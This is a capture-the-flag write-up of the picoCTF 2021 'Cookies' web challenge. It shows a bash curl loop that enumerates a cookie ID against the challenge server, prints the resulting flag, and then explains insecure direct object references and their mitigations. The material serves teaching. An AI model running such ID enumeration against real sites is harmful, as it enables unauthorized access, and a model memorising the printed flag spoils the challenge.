# Cookies

> by madStacks · picoCTF 2021
> Web Exploitation, Easy difficulty
>
> Who doesn't love cookies? Try to figure out the best one.

## Intro

We are given a URL, and we can infer some context clues of what the challenge is about from the title, description, and the index page of the target.

The cookies that the challenge refers to are, of course, a nod to [web cookies](https://www.geeksforgeeks.org/websites-apps/understanding-cookies-in-web-browsers/).

## Enumeration

Upon entering the website, a text input field is visible, with "snickerdoodle" as the placeholder, prompting for different kinds of cookies.

<img src="./images/index.png" alt="input prompt" width="500"> 

Given the challenge's hint regarding "cookies," my first instinct is to go to the [Developer Tools](https://www.geeksforgeeks.org/javascript/browser-developer-tools/) and look for the cookies in the *Application* tab. The cookie is simply labelled "name" and initially has the value of -1.

<img src="./images/cookie_name_value.png" alt="cookie table in application tab" width="500"> 

Seeing that it is a small integer, this seems like an index or ID of sorts.

## Hypothesis

I type in "snickerdoodle" in the text field, which gives me the following response

<img src="./images/response.png" alt="page saying "I love snickerdoodle cookies!"" width="500"> 

It also changes my cookie's value to 0.

Looking at the *Network* tab, it sends a POST request to a subdirectory `/search` with my input as the payload, changing my cookie, then it sends a GET request to a subdirectory with the name `/check`.

Likewise, trying out different cookies like "oatmeal raisin" or "sugar" gives us similar responses with different cookie values, supporting our previous hypothesis.

Manually changing the cookie to a value of 1, gives the response "I love chocolate chip cookies!" 

Typing in something random like "foo," gives the response "That doesn't appear to be a valid cookie" and sets the cookie value back to -1.

<img src="./images/not_cookie.png" alt="not a cookie" width="500"> 

## Solution

Since we understand that each "cookie" is tied to its own *ID* or *cookie value,* we should iterate over different cookie values to find the "best one."

In order to speed things up, I wrote a bash loop that sends multiple requests with different cookies. Since curl responds with the whole page's HTML, I used grep to slice out the flag, which always follows the pattern `picoCTF{.*}` in plaintext.

```bash
for i in {1..20}; do
    # replaced the actual port number with a placeholder (<PORT>)
    curl --no-progress-meter http://wily-courier.picoctf.net:<PORT>/check -b "name=$i" | \
        grep "picoCTF{.*}"
done
```

> [!NOTE]
> I used a range of 1 to 20 arbitrarily, though looking back, it is probably best to use a wider range of numbers.

After a few iterations, the flag is found:

```HTML
<p style="text-align:center; font-size:30px;"><b>Flag</b>: <code>picoCTF{3v3ry1_l0v3s_c00k135_a4dadb49}
```

> [!NOTE]
> This output is likely truncated by grep, not having a closing `</code>` tag due to it being on a different line.

To find out the exact cookie that lead to the flag, I modified the loop a little to print out the iteration number when it finds the flag.

```bash
for i in {1..20}; do
    curl --no-progress-meter http://wily-courier.picoctf.net:<PORT>/check -b "name=$i" | \
        grep "picoCTF{.*}" && echo "cookie: $i"
done
```

```bash
            <p style="text-align:center; font-size:30px;"><b>Flag</b>: <code>picoCTF{3v3ry1_l0v3s_c00k135_a4dadb49}
cookie: 18
```

```
picoCTF{3v3ry1_l0v3s_c00k135_a4dadb49}
```

## Takeaway

This challenge demonstrates a [Broken Access Control](https://owasp.org/Top10/2025/A01_2025-Broken_Access_Control/) (BAC) vulnerability, or more specifically, an [Insecure Direct Object Reference](https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html). This is a type of vulnerability where attackers are able to access objects by manipulating identifiers due to a lack of authorization or access control checks.

## Mitigation

### Access Control

Implement access control checks for any accessible sensitive information. Each access attempt should be verified by the server. 

Additionally, suspicious access or access attempts should trigger alerts, and the offending client should ideally be slowed down or blocked.

Users should ideally not be able to see session identifiers. In the case that it must be exposed, it should be cryptographically complex and backed by authentication.

### Defense-In-Depth

Using complex identifiers can add an important security layer as a defense-in-depth measure. However, security through obscurity should not be relied on as a primary security measure and should remain as a supplementary measure.
